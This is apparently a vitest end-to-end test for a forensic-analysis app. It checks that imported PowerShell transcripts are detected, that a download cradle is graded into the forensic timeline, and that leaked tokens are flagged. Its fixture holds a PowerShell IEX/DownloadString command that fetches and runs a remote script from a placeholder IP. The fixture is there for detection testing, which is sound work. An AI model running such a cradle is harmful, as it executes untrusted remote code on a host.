import { describe, it, expect } from "vitest";
import type { Express } from "express";
import { mkdtemp } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import request from "supertest";
import { CaseStore } from "../../src/storage/caseStore.js";
import { createApp, buildRuntimePipeline } from "../../src/server.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { ImportMetaStore } from "../../src/analysis/importMeta.js";
import { SuperTimelineStore } from "../../src/analysis/superTimelineStore.js";
import { ForensicGateControlStore } from "../../src/analysis/forensicGateControl.js";
import { fakeToken } from "../helpers/printedSecretSamples.js";
import { pollFor, POLL_TIMEOUT_MS } from "../helpers/poll.js";

// #3694 end to end through the real /import route with NO AI provider: a Log Analytics transcript
// export and a transcript .txt are detected as PowerShell transcripts; a download cradle typed at the
// prompt reaches the forensic timeline graded up; a benign command lands in the super-timeline only;
// re-importing the same file adds nothing. Synthetic hosts, users and commands only.
const SEP = "**********************";
const FILE = String.raw`C:\Transcripts\PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt`;
const LINES = [
  "\uFEFF" + SEP,
  "Windows PowerShell transcript start",
  "Start time: 20990102030405",
  String.raw`Username: CONTOSO\alice`,
  "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)",
  "Host Application: powershell.exe -NoLogo",
  "Process ID: 4242",
  SEP,
  SEP,
  "Command start time: 20990102030410",
  SEP,
  "PS>hostname",
  "WS01",
  fakeToken(),
  SEP,
  "Command start time: 20990102030420",
  SEP,
  "PS>IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')",
  SEP,
];
const LAW = {
  filename: "PSTranscript_CL.jsonl",
  text: LINES.map((RawData, i) =>
    JSON.stringify({
      TimeGenerated: `2099-01-02T03:04:${String(10 + i).padStart(2, "0")}Z`,
      Computer: "ws01.contoso.example",
      FilePath: FILE,
      RawData,
      Type: "PSTranscript_CL",
    }),
  ).join("\n"),
};
const TXT = { filename: "PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt", text: LINES.join("\r\n") };

async function makeApp() {
  const root = await mkdtemp(join(tmpdir(), "dfir-pstranscript-"));
  const store = new CaseStore(root);
  const stateStore = new StateStore(store);
  const superTimelineStore = new SuperTimelineStore(store);
  const importMetaStore = new ImportMetaStore(store);
  const pipeline = buildRuntimePipeline({
    provider: undefined, // no AI at all: any AI call would have nothing to call
    synthesisProvider: undefined,
    stateStore,
    store,
    imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
  });
  const app = createApp(store, {
    pipeline,
    stateStore,
    importMetaStore,
    superTimelineStore,
    forensicGateControlStore: new ForensicGateControlStore(store), // the demote that moves Info rows out
  });
  await request(app).post("/cases").send({ caseId: "c1", name: "n", investigator: "i", aiProvider: null });
  return { app, stateStore, superTimelineStore, importMetaStore };
}

async function settle(meta: ImportMetaStore, stored: string): Promise<void> {
  await pollFor(
    () => `import-meta to record '${stored}'`,
    async () => ((await meta.load("c1")).lastImportFile === stored ? true : undefined),
  );
  await new Promise((r) => setTimeout(r, 300));
}

async function startImport(app: Express, file: { filename: string; text: string }) {
  const res = await request(app).post("/cases/c1/import").send(file);
  expect(res.status).toBe(202);
  return res.body as { file: string; kind?: string };
}

describe("#3694 — PowerShell transcripts through the import route, no AI", () => {
  for (const [name, file] of [
    ["Log Analytics rows", LAW],
    ["transcript file", TXT],
  ] as const) {
    it(
      `protects: ${name} — a graded command reaches the forensic timeline and a benign one only the super-timeline; fails_when: detection, grading or placement is wrong`,
      async () => {
        const { app, stateStore, superTimelineStore, importMetaStore } = await makeApp();
        const res = await startImport(app, file);
        expect(res.kind).toBe("pstranscript");
        await settle(importMetaStore, res.file);

        const state = await stateStore.load("c1");
        const cradle = state.forensicTimeline.find((e) => e.description.includes("DownloadString"));
        expect(cradle, "download cradle in the forensic timeline").toBeDefined();
        expect(cradle!.severity).not.toBe("Info");
        expect(cradle!.mitreTechniques).toContain("T1059.001");
        expect(cradle!.sources).toContain("PowerShell transcript");
        expect(state.forensicTimeline.some((e) => e.description.endsWith(": hostname"))).toBe(false);
        const sup = await superTimelineStore.query("c1", { limit: 1000 });
        expect(sup.events.some((e) => e.description.endsWith(": hostname"))).toBe(true);
        // #4162: the printed token is named in the forensic timeline; its value stays in the output row.
        const secret = state.forensicTimeline.filter((e) =>
          e.description.includes("shows a secret in the output"),
        );
        expect(secret.map((e) => e.severity)).toEqual(["Medium"]);
        expect(JSON.stringify(state)).not.toContain(fakeToken());
        expect(sup.events.some((e) => e.message?.includes(fakeToken()))).toBe(true);
        expect(state.iocs.map((i) => i.value)).toContain("198.51.100.7");
      },
      POLL_TIMEOUT_MS * 2,
    );
  }

  it(
    "protects: re-importing the same export adds nothing; fails_when: either timeline grows on the second import",
    async () => {
      const { app, stateStore, superTimelineStore, importMetaStore } = await makeApp();
      const counts = async () => ({
        forensic: (await stateStore.load("c1")).forensicTimeline.length,
        super: (await superTimelineStore.query("c1", { limit: 1000 })).total,
      });
      const first = await startImport(app, LAW);
      await settle(importMetaStore, first.file);
      const before = await counts();
      expect(before.forensic + before.super).toBeGreaterThan(0);
      const again = await startImport(app, LAW);
      await settle(importMetaStore, again.file);
      expect(await counts()).toEqual(before);
    },
    POLL_TIMEOUT_MS * 3,
  );
});
